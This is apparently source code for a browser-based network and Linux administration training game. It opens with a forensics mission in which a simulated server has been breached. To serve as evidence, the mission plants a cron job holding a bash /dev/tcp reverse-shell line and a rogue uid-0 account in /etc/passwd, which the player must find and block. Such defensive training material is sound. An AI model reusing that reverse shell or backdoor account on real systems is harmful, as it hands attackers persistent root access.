`# installed 03 Oct 23:52 — looks legit, isn't
*/5 * * * * root /bin/bash -c 'bash -i >& /dev/tcp/${FORENSIC_IP}/4444 0>&1'
`};
      d.fs['/etc/passwd']={t:'f',c: d.fs['/etc/passwd'].c + `webadmin:x:1001:1001::/home/webadmin:/bin/bash\nsupport:x:0:0::/home/support:/bin/bash\n`};
      world.devices={'web-01':d}; world.activeId='web-01';
    },
    objectives:[
      {id:'vector', text:'Confirm the intrusion: brute force then a successful SSH login', hint:'grep Accepted /var/log/auth.log      (the attacker IP appears right after the failures)', check:()=>!!world.events.fx_auth },
      {id:'web', text:'Trace the attacker\'s web probing in the nginx access log', hint:'grep -i sqlmap /var/log/nginx/access.log      (or: cat /var/log/nginx/access.log)', check:()=>!!world.events.fx_web },
      {id:'persist', text:'Find the persistence mechanism (backdoor cron job)', hint:'ls /etc/cron.d\ncat /etc/cron.d/apache-backup', check:()=>!!world.events.fx_persist },
      {id:'rogue', text:'Identify the rogue uid-0 account added during the breach', hint:'grep :0: /etc/passwd      (an account other than root with UID 0)', check:()=>!!world.events.fx_user },
      {id:'contain', text:'Contain it: block the attacker IP (198.51.100.23)', hint:`sudo ufw deny from ${FORENSIC_IP}`, check:()=>attackerBlocked(FORENSIC_IP) },
    ]
  }
];
/* true if an IP is blocked by either ufw or an iptables DROP */
function attackerBlocked(ip){ return attackerBlockedOn(D(),ip); }

/* ------------------------------ ranks / xp ------------------------------- */
const RANKS = [
  [0,'Intern'],[150,'Junior Operator'],[600,'Operator'],[1500,'Senior Operator'],
  [2600,'Engineer'],[3900,'Senior Engineer'],[5400,'Principal SRE'],[7000,'NOC Legend']
];
function rankFor(xp){ let r='Intern'; for(const [t,n] of RANKS){ if(xp>=t) r=n; } return r; }
/* XP is always derived from what was earned, never incremented, so it cannot be farmed */
function totalXP(){ return Object.values(world.awards).reduce((a,b)=>a+b,0)+100*MISSIONS.filter(m=>world.completed.has(m.id)).length; }
function syncXP(){
  const was=world.rank; world.xp=totalXP(); world.rank=rankFor(world.xp);
  $('#xp').textContent=world.xp; $('#rank').textContent=world.rank; renderRank();
  return was!==undefined&&was!==world.rank&&RANKS.findIndex(r=>r[1]===world.rank)>RANKS.findIndex(r=>r[1]===was);
}
const XP_FULL=25, XP_REVEALED=15;
function award(m,o){
  if(world.mode!=='lab') return 0;
  const k=m.id+':'+o.id; if(k in world.awards) return 0;
  return world.awards[k]=(world.hintLvl[o.id]||0)>=3?XP_REVEALED:XP_FULL;
}

/* ------------------------------ terminal I/O ----------------------------- */
const out = ()=>$('#output');
const term = ()=>$('#terminal');
function scrollDown(){ const t=term(); t.scrollTop=t.scrollHeight; }

function printLine(text, cls){ emit(text==null?'':String(text),cls,false); }
/* every line goes through here: to the screen, or into the pipe when a pipeline is capturing */
function emit(s,cls,html){
  const stderr=cls==='err'||cls==='sys'||cls==='complete';
  if(cls==='err'&&!world.status) world.status=1;
  if(cls==='err'&&world.hushErr) return;
  if(world.capture&&(!stderr||(cls==='err'&&world.mergeErr))){
    const plain=html?s.replace(/<[^>]*>/g,'').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&amp;/g,'&'):s;
    world.capture.push(...plain.split('\n')); return;
  }
  const d=el('div','line '+(cls||'out'));
  if(html) d.innerHTML=s; else d.textContent=s;
  if(world.hold) world.shown.push(d.textContent);
  out().appendChild(d); scrollDown();
}
function printBlock(text, cls){ String(text).split('\n').forEach(l=>printLine(l,cls)); }
function printHTML(html, cls){ emit(html,cls,true); }
function printCmdEcho(cmdText){
  const d=el('div','line cmd');
  const pr=el('span','pr'+promptClass()); pr.textContent=promptStr(); d.appendChild(pr);
  const c=el('span'); c.textContent=cmdText; d.appendChild(c);
  out().appendChild(d); scrollDown();
}

function promptStr(){
  if(world.ask) return world.ask.prompt;
  const d=D(); if(!d) return '$ ';
  if(d.kind==='linux'){
    const home='/home/'+d.user;
    const cwd = d.cwd===home ? '~' : (d.cwd.startsWith(home+'/') ? '~'+d.cwd.slice(home.length) : d.cwd);
    return `${d.user}@${d.hostname}:${cwd}$ `;
  }
  const h=d.hostname;
  return d.mode==='user' ? `${h}> ` : d.mode==='priv' ? `${h}# ` : d.mode==='config' ? `${h}(config)# `
       : d.mode==='config-dhcp' ? `${h}(dhcp-config)# ` : d.mode==='config-if'&&(d.curIf||'').includes('.') ? `${h}(config-subif)# ` : `${h}(${d.mode})# `;
}
function promptClass(){ const d=D(); return d&&d.kind==='cisco' ? ' cisco' : ''; }
/* devices the player may log in to (the provider's router is only simulated) */
const consoleIds=()=>Object.keys(world.devices).filter(k=>!world.devices[k].hidden);
/* switch the active console to another device present in this lab */
function connectDevice(id){
  if(!world.devices[id]){ return false; }
  if(id===world.activeId){ printLine(`[ already on ${D().hostname} ]`,'sys'); return true; }
  world.activeId=id; const d=D();
  printLine(`[ console → ${d.hostname} ]`,'info');
  refreshPrompt(); renderRack(); persist(); return true;
}
function metaConnect(name){
  if(!name){ printLine('usage: connect <device>   e.g. connect R2','sys'); return; }
  const id=consoleIds().find(k=> k.toLowerCase()===name.toLowerCase() || world.devices[k].hostname.toLowerCase()===name.toLowerCase());
  if(!id){ printLine(`no device "${name}" in this lab. available: ${consoleIds().map(k=>world.devices[k].hostname).join(', ')}`,'err'); return; }
  connectDevice(id);
}
function refreshPrompt(){ const s=$('#promptSpan'); s.textContent=promptStr(); s.className='pr'+promptClass(); updateTermTop(); }
function updateTermTop(){
  const d=D(); if(!d) return;
  $('#termWho').innerHTML = d.kind==='linux'
    ? `<b>${escapeHTML(d.user)}</b>@${escapeHTML(d.hostname)} — console`
    : `<b>console</b> — ${escapeHTML(d.hostname)} (IOS)`;
}

/* ============================ LINUX INTERPRETER =========================== */
function resolvePath(p){
  const d=D();
  if(!p) return d.cwd;
  if(p==='~') return '/home/'+d.user;
  if(p.startsWith('~/')) p='/home/'+d.user+p.slice(1);
  const base = p.startsWith('/') ? [] : d.cwd.split('/').filter(Boolean);
  for(const part of p.split('/')){
    if(part===''||part==='.') continue;
    if(part==='..'){ base.pop(); continue; }
    base.push(part);
  }
  return '/'+base.join('/');
}
function fsGet(path){ return D().fs[realPath(path==='/'?'/':path.replace(/\/+$/,''))]; }
/* follow symbolic links (nodes {t:'l',to}) in any part of the path */
function realPath(p){
  const d=D(); if(!d.links||p==='/') return p;
  for(let hop=0;hop<12;hop++){ const S=p.split('/').slice(1); let at='', moved=false;
    for(let i=0;i<S.length;i++){ const n=d.fs[at+'/'+S[i]]; if(n&&n.t==='l'){ p=resolvePath((n.to[0]==='/'?n.to:(at||'/')+'/'+n.to)+(i<S.length-1?'/'+S.slice(i+1).join('/'):'')); moved=true; break; } at+='/'+S[i]; }
    if(!moved) return p; }
  return p+'/(too many links)';
}
function childrenOf(dir){
  dir = dir==='/'?'':realPath(dir.replace(/\/+$/,''));
  const set=new Set();
  for(const k of Object.keys(D().fs)){
    if(k==='/'||k===dir) continue;
    if(k.startsWith(dir+'/')){ const first=k.slice(dir.length+1).split('/')[0]; if(first) set.add(first); }
  }
  return [...set].sort();
}


/* runs one already-split command; pipelines and chaining live in js/shell.js */
function execSimple(parts){
  const line=parts.map(p=>/[\s|&;<>"']/.test(p)||p===''?"'"+p+"'":p).join(' ');
  let elevated=false; world.asUser=null; world.elevated=false;
  if(parts[0]==='sudo'&&parts[1]==='-u'&&parts[2]&&parts[3]){
    if(!passwdRows().some(r=>r[0]===parts[2])){ printLine(`sudo: unknown user ${parts[2]}`,'err'); return; }
    world.asUser=parts[2]==='root'?null:parts[2]; elevated=!world.asUser; parts=parts.slice(3);
  } else if(parts[0]==='sudo'){
    elevated=true; parts=parts.slice(1);
    if(!parts.length){ printLine('usage: sudo <command>','err'); return; }
    if(parts[0]==='-l'){ printBlock(`User ${D().user} may run the following commands on ${D().hostname}:\n    (ALL : ALL) ALL`); return; }
    if(/^-/.test(parts[0])||parts[0]==='su'){ printLine('(root shells are disabled on this host; prefix each command with sudo)','sys'); world.status=1; return; }
  }
  const cmd=parts[0], a=parts.slice(1), d=D(); world.elevated=elevated;

  if(cmd.startsWith('./')){
    const p=resolvePath(cmd); const node=fsGet(p);
    if(!node||node.t!=='f'){ printLine(`bash: ${cmd}: No such file or directory`,'err'); return; }
    if(!node.x){ printLine(`bash: ${cmd}: Permission denied`,'err'); printLine(`(make it executable first:  chmod +x ${cmd.slice(2)})`,'sys'); return; }
    return void runScript(p, cmd);
  }

  switch(cmd){
    case 'help': return cmdHelp();
    case 'clear': out().innerHTML=''; return;
    case 'pwd': world.events.pwd=true; printLine(d.cwd); return check();
    case 'whoami': world.events.whoami=true; printLine(world.asUser||(elevated?'root':d.user)); return check();
    case 'id': case 'groups': return cmdId(cmd,a[0]||world.asUser||(elevated?'root':d.user));
    case 'hostname': printLine(d.hostname); return;
    case 'uname': printLine(a.includes('-a')?`Linux ${d.hostname} 6.8.0-45-generic #45-Ubuntu SMP x86_64 GNU/Linux`:'Linux'); return;
    case 'date': return cmdDate(a);
    case 'uptime': printLine(` ${new Date().toTimeString().slice(0,8)} up 3 days,  4:21,  1 user,  load average: ${loadAvg().join(', ')}`); return;
    case 'echo': return cmdEcho(a);
    case 'history': world.history.forEach((h,i)=>printLine(`  ${String(i+1).padStart(3)}  ${h}`)); return;
    case 'man': return cmdMan(a[0]);
    case 'ls': return cmdLs(a);
    case 'cd': return cmdCd(a[0]);
    case 'mkdir': { const t=a.filter(x=>!x.startsWith('-')); if(!t.length){printLine('mkdir: missing operand','err');return;}
      t.forEach(x=>{ const p=resolvePath(x), up=p.replace(/\/[^/]+$/,'')||'/', deep=a.includes('-p');
        if(needsRoot(p)&&!elevated){ printLine(`mkdir: cannot create directory '${x}': Permission denied`,'err'); return; }
        if(fsGet(p)){ if(!deep) printLine(`mkdir: cannot create directory '${x}': File exists`,'err'); return; }
        if(!fsGet(up)&&!deep){ printLine(`mkdir: cannot create directory '${x}': No such file or directory`,'err'); return; }
        p.split('/').slice(1).reduce((acc,k)=>{ const q=acc+'/'+k; if(!d.fs[q]) d.fs[q]={t:'d'}; return q; },''); }); return; }
    case 'touch': { if(!a[0]){printLine('touch: missing file operand','err');return;} a.filter(x=>!x.startsWith('-')).forEach(x=>{ const p=resolvePath(x); if(needsRoot(p)&&!elevated){ printLine(`touch: cannot touch '${x}': Permission denied`,'err'); return; } if((fsGet(p.replace(/\/[^/]+$/,'')||'/')||{}).t!=='d'){ printLine(`touch: cannot touch '${x}': No such file or directory`,'err'); return; } if(!fsGet(p)) d.fs[realPath(p)]={t:'f',c:''}; }); return; }
    case 'ps': return cmdPs(a);
    case 'free': printBlock(`               total        used        free      shared  buff/cache   available\nMem:         3.8Gi       612Mi       2.4Gi        12Mi       780Mi       3.0Gi\nSwap:        2.0Gi          0B       2.0Gi`); return;
    case 'ip': return cmdIp(a, elevated, line);
    case 'ifconfig': return cmdIfconfig(a, elevated);
    case 'ping': return cmdPing(a);
    case 'curl': case 'wget': return cmdCurl(a, cmd);
    case 'ss': case 'netstat': return cmdSs(a);
    case 'systemctl': return cmdSystemctl(a, elevated);
    case 'service': { if(a[0]&&a[1]) return cmdSystemctl([a[1],a[0]], elevated); printLine('Usage: service < option > | --status-all | [ service_name [ command ] ]','err'); return; }
    case 'ufw': return cmdUfw(a, elevated);
    case 'iptables': return cmdIptables(a, elevated);
    case 'apt': case 'apt-get': return cmdApt(a, elevated);
    case 'nano': case 'vi': case 'vim': return cmdNano(a, elevated);
    case 'docker': return cmdDocker(a);
    case 'bash': case 'sh': { if(a[0]){ return void runScript(resolvePath(a[0]), a[0]); } printLine('(interactive shell is not available in this lab)','sys'); return; }
    case 'make': { const t=a[0]||'test'; if(t==='test'||t==='ci'){ const p=fsGet(d.cwd+'/run-ci.sh')?d.cwd+'/run-ci.sh':'/home/ops/app/run-ci.sh'; return void runScript(p,'make '+t); } printLine(`make: *** No rule to make target '${a[0]}'.  Stop.`,'err'); return; }
    case 'chmod': return cmdChmod(a,elevated);
    case 'chown': return cmdChown(a,elevated);
    case 'exit': case 'logout': if(d.sshFrom&&world.devices[d.sshFrom]) return sshLeave(); printLine('logout','sys'); printLine('(you are at the physical console; there is no remote session to close)','sys'); return;
    case 'ssh': return cmdSsh(a);
    default:
      if(EXTRA_CMDS[cmd]) return EXTRA_CMDS[cmd](a, elevated, line);
      printLine(`${cmd}: command not found`,'err'); world.status=127;
      if(!didYouMean(cmd,LINUX_CMDS,elevated?'sudo ':'')) printLine(`type 'help' to see available commands`,'sys');
  }
}

function cmdLs(a){
  const flags=a.filter(x=>x.startsWith('-')).join('');
  const targets=a.filter(x=>!x.startsWith('-'));
  if(targets.length>1){ const isD=x=>(fsGet(resolvePath(x))||{}).t==='d'&&!flags.includes('d'), F=targets.filter(x=>!isD(x)), G=targets.filter(isD); F.forEach(x=>cmdLs([...a.filter(y=>y.startsWith('-')),x])); G.forEach((x,i)=>{ printLine(`${i||F.length?'\n':''}${x}:`); cmdLs([...a.filter(y=>y.startsWith('-')),x]); }); return; }
  const long=flags.includes('l'), all=flags.includes('a');
  const path=targets[0]?resolvePath(targets[0]):D().cwd;
  const link=D().fs[path]&&D().fs[path].t==='l'?D().fs[path]:null, node=fsGet(path)||link;
  if(link&&(long||node===link)&&!/\/$/.test(targets[0])){ printLine(long?`lrwxrwxrwx  1 ${ownerOf(path,link).join(' ')} ${link.to.length} Oct  4 03:11 ${targets[0]} -> ${link.to}`:targets[0]); return check(); }
  if(!node){ printLine(`ls: cannot access '${targets[0]}': No such file or directory`,'err'); world.status=2; return; }
  if(node.t==='d'&&!flags.includes('d')&&!canRead(path,node)){ printLine(`ls: cannot open directory '${targets[0]||'.'}': Permission denied`,'err'); return; }
  world.events.ls=true;
  if(node.t==='f'||flags.includes('d')){ const [o,g]=ownerOf(path,node); printLine(long?`${node.t==='d'?'d':'-'}${rwx(modeOf(node))}  1 ${o} ${g} ${node.t==='d'?4096:nodeSize(node)} Oct  4 03:11 ${targets[0]}`:targets[0]||path); return check(); }
  let items=childrenOf(path);
  if(all) items=['.','..',...items]; else items=items.filter(x=>x[0]!=='.');
  const fullOf = it => (it==='.'||it==='..') ? path : (path==='/'?'/'+it:path+'/'+it);
  const dirOf  = it => (it==='.'||it==='..') ? true : (fsGet(fullOf(it))||{}).t==='d';
  if(items.length===0) return check();
  if(long){
    printLine(`total ${items.length*4}`);
    for(const it of items){
      const ln=D().fs[realPath(path)+(realPath(path)==='/'?'':'/')+it]; if(ln&&ln.t==='l'){ printLine(`lrwxrwxrwx  1 ${ownerOf(fullOf(it),ln).map(x=>pad(x,4)).join(' ')} ${pad(ln.to.length,6)} Oct  4 03:11 ${it} -> ${ln.to}`); continue; }
      const isDir=dirOf(it); const sz=isDir?'4096':String(nodeSize(fsGet(fullOf(it))||{}));
      const nd=fsGet(fullOf(it))||{t:isDir?'d':'f'}, [ow,gr]=ownerOf(fullOf(it),nd), wd=Math.max(4,...items.flatMap(x=>ownerOf(fullOf(x),fsGet(fullOf(x))||{}).map(s=>s.length)));
      printLine(`${isDir?'d':'-'}${rwx(modeOf(nd))}  1 ${pad(ow,wd)} ${pad(gr,wd)} ${pad(flags.includes('h')?human(+sz):sz,6)} Oct  4 03:11 ${it}`);
    }
  } else if(world.capture){ items.forEach(it=>printLine(it));
  } else {
    printHTML(items.map(it=> dirOf(it)?`<span style="color:var(--cyan)">${escapeHTML(it)}</span>`:escapeHTML(it)).join('   '));
  }
  check();
}
function cmdCd(p){
  const d=D();
  if(!p||p==='~'){ d.cwd='/home/'+d.user; refreshPrompt(); return; }
  const path=resolvePath(p); const node=fsGet(path);
  if(!node){ printLine(`cd: ${p}: No such file or directory`,'err'); return; }
  if(node.t!=='d'){ printLine(`cd: ${p}: Not a directory`,'err'); return; }
  d.cwd=path; refreshPrompt();
}
/* highlight known attacker IPs (red) in any shown log line */
function hiIP(line){
  let h=escapeHTML(line);
  [ATTACKER,FORENSIC_IP].forEach(ip=>{ h=h.replaceAll(ip,`<span style="color:var(--red)">${ip}</span>`); });
  return h;
}
/* record that evidence at `path` has been surfaced (drives forensics objectives) */
function markViewed(path, shown){
  const e=world.events;
  if(path==='/var/log/auth.log'){
    if(/Failed password/.test(shown)||shown.includes(ATTACKER)) e.viewed_authlog=true;
    if(/Accepted/.test(shown)&&shown.includes(FORENSIC_IP)) e.fx_auth=true;
  }
  else if(path==='/var/log/nginx/access.log'){ if(shown.includes(FORENSIC_IP)||/sqlmap|Nikto/i.test(shown)) e.fx_web=true; }
  else if(path==='/etc/cron.d/apache-backup'){ if(/\/dev\/tcp\//.test(shown)) e.fx_persist=true; }
  else if(path==='/etc/passwd'){
    const byUid=/\$3\s*==\s*0/.test(world.lastLine);
    if(shown.split('\n').some(l=>/\bsupport\b/.test(l)&&(byUid||/\b0\b/.test(l)))) e.fx_user=true;
    if(/\broot\b/.test(shown)&&!passwdRows().some(r=>r[2]==='0'&&r[0]!=='root')) e.fx_clean=true;
  }
}

/* ---- networking ---- */
function cmdIp(a, elevated, line){
  const sub=a[0]||'';
  const denied=()=>printLine(`RTNETLINK answers: Operation not permitted   (try: sudo ${line})`,'err');
  if(['a','addr','address'].includes(sub)){
    if(a[1]==='add'||a[1]==='del'){
      if(!elevated) return denied();
      const spec=a[2]; const di=a.indexOf('dev');
      if(di<0||!a[di+1]){ printLine('Not enough information: "dev" argument is required.','err'); return; }
      const dev=a[di+1]; const e=D().interfaces[dev];
      if(!e){ printLine(`Cannot find device "${dev}"`,'err'); return; }
      if(a[1]==='del'){ e.ip=null; e.cidr=null; renderRack(); return check(); }
      if(!spec||!spec.includes('/')){ printLine('Error: inet prefix is expected rather than "'+(spec||'')+'".  (use e.g. 10.10.20.10/24)','err'); return; }
      const [ip,c]=spec.split('/');
      if(!isIP(ip)||isNaN(+c)||+c<0||+c>32){ printLine('Error: any valid prefix is expected rather than "'+spec+'".','err'); return; }
      e.ip=ip; e.cidr=+c; renderRack(); return check();
    }
    printBlock(linuxIpAddr(false)); world.events.ipaddr=true; return check();
  }
  if(['l','link'].includes(sub)){
    if(a[1]==='set'){
      if(!elevated) return denied();
      let i=2; if(a[i]==='dev') i++;
      const dev=a[i], state=(a[i+1]||'').toLowerCase();
      const e=D().interfaces[dev];
      if(!e){ printLine(`Cannot find device "${dev||''}"`,'err'); return; }
      if(state==='up') e.up=true; else if(state==='down') e.up=false;
      else { printLine('Error: either "up" or "down" is expected.','err'); return; }
      renderRack(); return check();
    }
    printBlock(linuxIpAddr(true)); world.events.ipaddr=true; return check();
  }
  if(['r','route'].includes(sub)){
    if(a[1]==='add'){
      if(!elevated) return denied();
      if(a[2]==='default'&&a[3]==='via'){
        const gw=a[4];
        if(!isIP(gw)){ printLine(`Error: inet address is expected rather than "${gw||''}".`,'err'); return; }
        const e=D().interfaces.eth0;
        if(!e.up||!e.ip){ printLine('Error: Nexthop has invalid gateway.   (eth0 needs an address and must be up first)','err'); return; }
        if(!sameSubnet(gw,e.ip,e.cidr)){ printLine('Error: Nexthop has invalid gateway.   (gateway is not on the eth0 subnet)','err'); return; }
        D().routes=D().routes.filter(r=>!r.default); D().routes.push({default:true,via:gw}); return check();
      }
      printLine('Error: only "default via <gateway>" routes are supported in this lab.','err'); return;
    }
    if(a[1]==='del'){ if(!elevated) return denied(); D().routes=D().routes.filter(r=>!r.default); return check(); }
    const r=linuxIpRoute(); if(r) printBlock(r); return;
  }
  printLine(`Object "${sub}" is unknown, try "ip help".`,'err');
}
function linuxIpAddr(linkOnly){
  const e=D().interfaces.eth0;
  let lo=`1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00`;
  if(!linkOnly) lo+=`
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever`;
  let eth=`2: eth0: ${e.up?'<BROADCAST,MULTICAST,UP,LOWER_UP>':'<BROADCAST,MULTICAST>'} mtu 1500 qdisc fq_codel state ${e.up?'UP':'DOWN'} group default qlen 1000
    link/ether ${e.mac} brd ff:ff:ff:ff:ff:ff`;
  if(!linkOnly&&e.ip) eth+=`
    inet ${e.ip}/${e.cidr} brd ${brdOf(e.ip,e.cidr)} scope global eth0
       valid_lft forever preferred_lft forever`;
  return lo+'\n'+eth;
}
function linuxIpRoute(){
  const e=D().interfaces.eth0; const L=[];
  const def=D().routes.find(r=>r.default);
  if(def) L.push(`default via ${def.via} dev eth0`);
  if(e.up&&e.ip) L.push(`${netOf(e.ip,e.cidr)}/${e.cidr} dev eth0 proto kernel scope link src ${e.ip}`);
  return L.join('\n');
}
function cmdIfconfig(a, elevated){
  const e=D().interfaces.eth0;
  if(a.length===0||a[0]==='-a'){
    let s=`eth0: flags=${e.up?'4163<UP,BROADCAST,RUNNING,MULTICAST>':'4098<BROADCAST,MULTICAST>'}  mtu 1500\n`;
    if(e.ip) s+=`        inet ${e.ip}  netmask ${cidrToMask(e.cidr)}  broadcast ${brdOf(e.ip,e.cidr)}\n`;
    s+=`        ether ${e.mac}  txqueuelen 1000  (Ethernet)\n\nlo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n        inet 127.0.0.1  netmask 255.0.0.0`;
    printBlock(s); world.events.ipaddr=true; return check();
  }
  const dev=a[0]; const iface=D().interfaces[dev];
  if(!iface){ printLine(`${dev}: error fetching interface information: Device not found`,'err'); return; }
  if(a.length===1){ printBlock(linuxIpAddr(false)); world.events.ipaddr=true; return check(); }
  if(!elevated){ printLine('SIOCSIFFLAGS: Operation not permitted   (try sudo)','err'); return; }
  if(isIP(a[1])){ iface.ip=a[1]; const ni=a.indexOf('netmask'); iface.cidr=(ni>=0?maskToCidr(a[ni+1]):24)||24; iface.up=true; }
  if(a.includes('up')) iface.up=true;
  if(a.includes('down')) iface.up=false;
  renderRack(); check();
}
function cmdPing(a){
  let host=null; const ci=a.indexOf('-c'), cnt=ci>=0?Math.min(10,Math.max(1,+a[ci+1]||4)):4;
  for(let i=0;i<a.length;i++){ const t=a[i]; if(['-c','-i','-W','-w','-s'].includes(t)){ i++; continue; } if(t.startsWith('-')) continue; host=t; break; }
  if(!host){ printLine('ping: usage error: Destination address required','err'); return; }
  const e=D().interfaces.eth0;
  const isLocal = host==='localhost'||host==='127.0.0.1';
  const asked=host; if(!isLocal&&!isIP(host)){ const r=resolveHost(host); if(!r.ip){ printLine(`ping: ${host}: ${r.down?'Temporary failure in name resolution':'Name or service not known'}`,'err'); return; } host=r.ip; }
  const shown=isLocal?'127.0.0.1':host;
  let result;
  if(isLocal) result='ok';
  else if(world.net) result=netPing(world.activeId,host);
  else if(!e.up||!e.ip) result='net';
  else if(sameSubnet(host,e.ip,e.cidr)) result=(host===GATEWAY||host===JUMPHOST||host===e.ip||!!deviceAt(host))?'ok':'host';
  else if(D().routes.find(r=>r.default)) result=(host==='8.8.8.8'||host==='1.1.1.1'||Object.values(DNS).includes(host))?'ok':'timeout';
  else result='net';
  if(!isLocal&&!world.net) netPulse(world.activeId,host,result==='ok');
  if(result==='net'){ printLine('ping: connect: Network is unreachable','err'); return; }
  printLine(`PING ${isIP(asked)?shown:asked} (${shown}) 56(84) bytes of data.`);
  if(result==='ok'){
    for(let i=1;i<=cnt;i++) printLine(`64 bytes from ${shown}: icmp_seq=${i} ttl=64 time=${(0.3+Math.random()*0.4).toFixed(3)} ms`);
    printLine(''); printLine(`--- ${shown} ping statistics ---`);
    printLine(`${cnt} packets transmitted, ${cnt} received, 0% packet loss, time ${(cnt-1)*1013+2}ms`,'ok');
    if(!isLocal&&!sameSubnet(host,e.ip,e.cidr)) world.events.ping_ext=true;
    printLine('rtt min/avg/max/mdev = 0.312/0.401/0.498/0.052 ms','ok');
    if(host===GATEWAY){ world.events.ping_gw=true; check(); }
  } else if(result==='host'){
    world.status=1; for(let i=1;i<=cnt;i++) printLine(`From ${e.ip} icmp_seq=${i} Destination Host Unreachable`,'warn');
    printLine(''); printLine(`--- ${shown} ping statistics ---`);
    printLine(`${cnt} packets transmitted, 0 received, +${cnt} errors, 100% packet loss, time ${(cnt-1)*1017+2}ms`,'warn');
  } else {
    world.status=1; printLine(''); printLine(`--- ${shown} ping statistics ---`);
    printLine(`${cnt} packets transmitted, 0 received, 100% packet loss, time ${(cnt-1)*1025+1}ms`,'warn');
    if(!world.net) printLine('(external hosts other than 8.8.8.8 / 1.1.1.1 are not simulated)','sys');
  }
}
function cmdSs(){
  const incident = M().threat===ATTACKER;
  const blocked = attackerBlocked(ATTACKER);
  let rows=`State    Recv-Q Send-Q  Local Address:Port    Peer Address:Port
LISTEN   0      128           0.0.0.0:22           0.0.0.0:*
LISTEN   0      128              [::]:22              [::]:*`;
  if(D().services.nginx.running) rows+=`
LISTEN   0      511           0.0.0.0:80           0.0.0.0:*`;
  Object.values(D().services).forEach(s=>{ if(s.port&&s.running) rows+=`\nLISTEN   0      4096                ${pad('*:'+s.port,20)} *:*`; });
  if(D().nginxTls&&D().services.nginx.running) rows+='\nLISTEN   0      511           0.0.0.0:443          0.0.0.0:*';
  if(D().interfaces.eth0.ip) rows+=`
ESTAB    0      0         ${D().interfaces.eth0.ip}:22      ${JUMPHOST}:51822`;
  if(incident&&!blocked) rows+=`
SYN-RECV 0      0         10.10.20.10:22     ${ATTACKER}:40231
SYN-RECV 0      0         10.10.20.10:22     ${ATTACKER}:40232
SYN-RECV 0      0         10.10.20.10:22     ${ATTACKER}:40233`;
  rows.split('\n').forEach(r=>printHTML(escapeHTML(r).replaceAll(ATTACKER,`<span style="color:var(--red)">${ATTACKER}</span>`)));
}

/* ---- services ---- */
function cmdSystemctl(a, elevated){
  if(systemctlExtra(a,elevated)) return;
  const action=a[0]; let svc=(a[1]||'').replace(/\.service$/,'');
  if(!action){ printLine('systemctl: too few arguments.','err'); return; }
  if(svc==='sshd') svc='ssh';
  const S=D().services;
  if(action==='status'||action==='is-active'||action==='is-enabled'){
    if(svc==='nginx'){
      if(!S.nginx.installed){ printLine('Unit nginx.service could not be found.','err'); return; }
      if(action==='is-active'){ printLine(S.nginx.running?'active':'inactive', S.nginx.running?'ok':'warn'); return; }
      if(action==='is-enabled'){ printLine(S.nginx.enabled?'enabled':'disabled', S.nginx.enabled?'ok':'warn'); return; }
      printBlock(
`● nginx.service - A high performance web server and a reverse proxy server
     Loaded: loaded (/lib/systemd/system/nginx.service; ${S.nginx.enabled?'enabled':'disabled'}; preset: enabled)
     Active: ${S.nginx.running?'active (running)':'inactive (dead)'}${S.nginx.running?' since Sat 2026-10-04 03:05:12 UTC':''}
       Docs: man:nginx(8)
   Main PID: ${S.nginx.running?'2050 (nginx)':'(none)'}`, S.nginx.running?'ok':'warn');
      (D().journal||[]).filter(e=>e.u==='nginx').slice(-3).forEach(e=>printLine(e.l,/fail/i.test(e.l)?'warn':'out'));
      if(!S.nginx.running) world.status=3;
      return;
    }
    if(svc==='ssh'){
      if(action==='is-active'){ printLine(S.ssh.running?'active':'inactive'); return; }
      if(action==='is-enabled'){ printLine('enabled'); return; }
      printBlock(
`● ssh.service - OpenBSD Secure Shell server
     Loaded: loaded (/lib/systemd/system/ssh.service; enabled; preset: enabled)
     Active: ${S.ssh.running?'active (running)':'inactive (dead)'} since Sat 2026-10-04 03:00:30 UTC
   Main PID: 612 (sshd)`, S.ssh.running?'ok':'warn');
      return;
    }
    if(svc==='ufw'){ printLine(`● ufw.service - Uncomplicated firewall\n     Active: ${D().firewall.enabled?'active (exited)':'inactive (dead)'}`); return; }
    if(S[svc]&&S[svc].installed) return unitStatus(action,svc);
    printLine(`Unit ${svc||'?'}.service could not be found.`,'err'); return;
  }
  if(['start','stop','restart','enable','disable','reload'].includes(action)){
    if(!elevated){ printLine(`Failed to ${action} ${svc}.service: Access denied`,'err'); printLine(`See system logs and 'systemctl status ${svc}.service' for details.   (try: sudo systemctl ${action} ${svc})`,'sys'); return; }
    if(svc==='nginx'){
      if(!S.nginx.installed){ printLine(`Failed to ${action} nginx.service: Unit nginx.service not found.`,'err'); return; }
      if((action==='start'||action==='restart'||action==='reload')&&diskFull()){
        S.nginx.running=false; logJournal(D(),'nginx','nginx: [emerg] open() "/var/log/nginx/access.log" failed (28: No space left on device)','nginx[2207]'); logJournal(D(),'nginx','nginx.service: Failed with result \'exit-code\'.');
        printBlock('Job for nginx.service failed because the control process exited with error code.\nSee "systemctl status nginx.service" and "journalctl -xeu nginx.service" for details.','err'); renderRack(); return check();
      }
      if(['start','restart','reload'].includes(action)&&!nginxApply()) return check();
      if(action==='start'||action==='restart'||action==='reload') S.nginx.running=true;
      if(action==='stop') S.nginx.running=false;
      if(action==='enable'){ S.nginx.enabled=true; printLine('Created symlink /etc/systemd/system/multi-user.target.wants/nginx.service → /lib/systemd/system/nginx.service.','sys'); }
      if(action==='disable'){ S.nginx.enabled=false; printLine('Removed "/etc/systemd/system/multi-user.target.wants/nginx.service".','sys'); }
      renderRack(); return check();
    }
    if(svc==='ssh'){
      if(action==='restart'||action==='reload'){ S.ssh.running=true; world.events.sshd_restarted=true; }
      if(action==='stop') S.ssh.running=false;
      if(action==='start') S.ssh.running=true;
      renderRack(); return check();
    }
    if(svc==='ufw'){ return; }
    if(S[svc]&&S[svc].installed){ unitChange(action,svc); renderRack(); return check(); }
    printLine(`Failed to ${action} ${svc}.service: Unit ${svc}.service not found.`,'err'); return;
  }
  printLine(`Unknown command verb ${action}.`,'err');
  didYouMean(action,['start','stop','restart','enable','disable','reload','status','is-active','is-enabled'],'systemctl ');
}

/* ---- firewall ---- */
function cmdUfw(a, elevated){
  const sub=a[0]; const f=D().firewall;
  if(sub==='status'){
    if(!f.enabled){ printLine('Status: inactive'); return; }
    const L=['Status: active','','To                         Action      From','--                         ------      ----'];
